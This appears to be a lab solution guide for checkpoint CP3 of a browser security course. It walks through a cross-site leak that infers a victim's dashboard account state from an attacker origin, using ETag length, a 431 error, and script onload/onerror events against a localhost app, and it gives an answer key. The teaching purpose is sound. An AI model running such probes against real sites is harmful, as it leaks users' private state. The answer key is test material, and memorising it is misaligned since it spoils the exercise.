# CP3: Account Dashboard State Solution

This is a step-by-step solution guide for students who cannot solve CP3 from the main mission brief.

## Objective

Infer one bounded dashboard/account state bucket without reading private dashboard internals as final proof.

## Prerequisites

- Victim app: `http://localhost:5006`
- Attacker harness: `http://localhost:5106`
- Browser DevTools or Burp Suite
- CP1 and CP2 should already be understood because CP3 uses the same browser-event observation pattern.

## Step-by-Step Solution

### Step 1 - Open the dashboard product route

#### Request

```http
GET /me/dashboard HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
Content-Type: text/html; charset=utf-8
```

The body is a normal MangaVault dashboard page. The exact ETag digest suffix after `1000-` is generated.

#### Reason

The dashboard is the realistic product surface for CP3. The seeded account state is in the matching bucket, so the dashboard's private metadata uses the longer validator shape. This is warm-up evidence only.

### Step 2 - Revalidate the dashboard route

#### Request

Copy the exact ETag from Step 1 and send it back:

```http
GET /me/dashboard HTTP/1.1
Host: localhost:5006
If-None-Match: W/"1000-..."
```

#### Expected Response

```http
HTTP/1.1 304 Not Modified
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
```

#### Reason

This shows that the dashboard route participates in private cache revalidation. The `If-None-Match` header carries the cached validator back to the server. `Cache-Control: private` does not prevent the user's own browser from revalidating private data.

### Step 3 - Run the attacker-origin matching-state probe

#### Request

Open the attacker harness:

```http
GET / HTTP/1.1
Host: localhost:5106
```

Then select `CP3 account state`, enter `group-a`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=account&value=group-a HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP3 account state
Challenge: group-a
Victim route: /me/dashboard?state=group-a

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onerror
Raw browser event: event.type = error
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable error callback. Compare with another challenge value.

Probe 1 | script.onerror | event.type = error | unavailable
Probe 2 | script.onerror | event.type = error | unavailable
Probe 3 | script.onerror | event.type = error | unavailable
Probe 4 | script.onerror | event.type = error | unavailable
Probe 5 | script.onerror | event.type = error | unavailable

Interpretation Prompt
This value consistently reaches one distinguishable branch.
This alone does not reveal the account state. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
group-a | stable error event | 5/5 | compare with another value
```

The internal reference revalidation for the matching branch reaches the lab header-boundary behavior and returns `431 Request Header Fields Too Large`.

#### Reason

There is no product UI that lets a user arbitrarily set or query account-state guesses. The attacker harness provides a controlled bounded guess. The matching branch creates the longer validator, so the browser fires `script.onerror` during revalidation.

### Step 4 - Run the attacker-origin non-matching-state probe

#### Request

Use the attacker harness again, select `CP3 account state`, enter `group-b`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=account&value=group-b HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP3 account state
Challenge: group-b
Victim route: /me/dashboard?state=group-b

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onload
Raw browser event: event.type = load
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable load callback. Compare with another challenge value.

Probe 1 | script.onload | event.type = load | unavailable
Probe 2 | script.onload | event.type = load | unavailable
Probe 3 | script.onload | event.type = load | unavailable
Probe 4 | script.onload | event.type = load | unavailable
Probe 5 | script.onload | event.type = load | unavailable

Interpretation Prompt
This value consistently reaches a distinguishable branch.
This alone does not reveal the account state. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
group-b | stable load event | 5/5 | compare with another value
```

The internal reference revalidation for the non-matching branch returns `304 Not Modified`, so the browser can reuse the cached script and fires `script.onload`.

#### Reason

The non-matching branch has the shorter validator and does not cross the local boundary. A stable load event is the browser-visible behavior for that branch.

### Step 5 - Decide the CP3 answer

#### Request

No new HTTP request is required. Use the repeated attacker-origin results from Step 3 and Step 4.

#### Expected Response

```text
group-a -> stable error event
group-b -> stable load event
```

If either value produces mixed observations, record `unstable`.

#### Reason

The valid CP3 inference is only a bounded account/dashboard state. It does not disclose profile data, credentials, database content, or arbitrary private fields.

## Expected Answer

- `group-a` matches the local account state.
- `group-b` does not match.
- Matching state branch produces the longer ETag and reaches the local header-boundary behavior.
- Non-matching state branch produces the shorter ETag and revalidates normally.
- `stable error event` maps to matching state.
- `stable load event` maps to non-matching state.
- If repeated observations disagree, the answer is `unstable`.

## Validation

Reference command validation:

```bash
./tests/test_checkpoints.sh
```

Internal reference routes:

```text
/private/probe.js?surface=account&value=group-a
/private/probe.js?surface=account&value=group-b
```

## Evidence Checklist

- Warm-up metadata notes for dashboard/account route behavior.
- Attacker-origin output for both bounded guesses.
- Stable browser behavior or `unstable`.
- One bounded account-state inference.
- Explanation that no profile, credential, or database content was disclosed.

## Common Failure Cases

- Claiming full account disclosure instead of bounded state inference.
- Putting the path in the `Host` header.
- Reporting direct dashboard headers as final proof.
- Reporting a result from fewer than five observations.
- Treating mixed observations as stable.
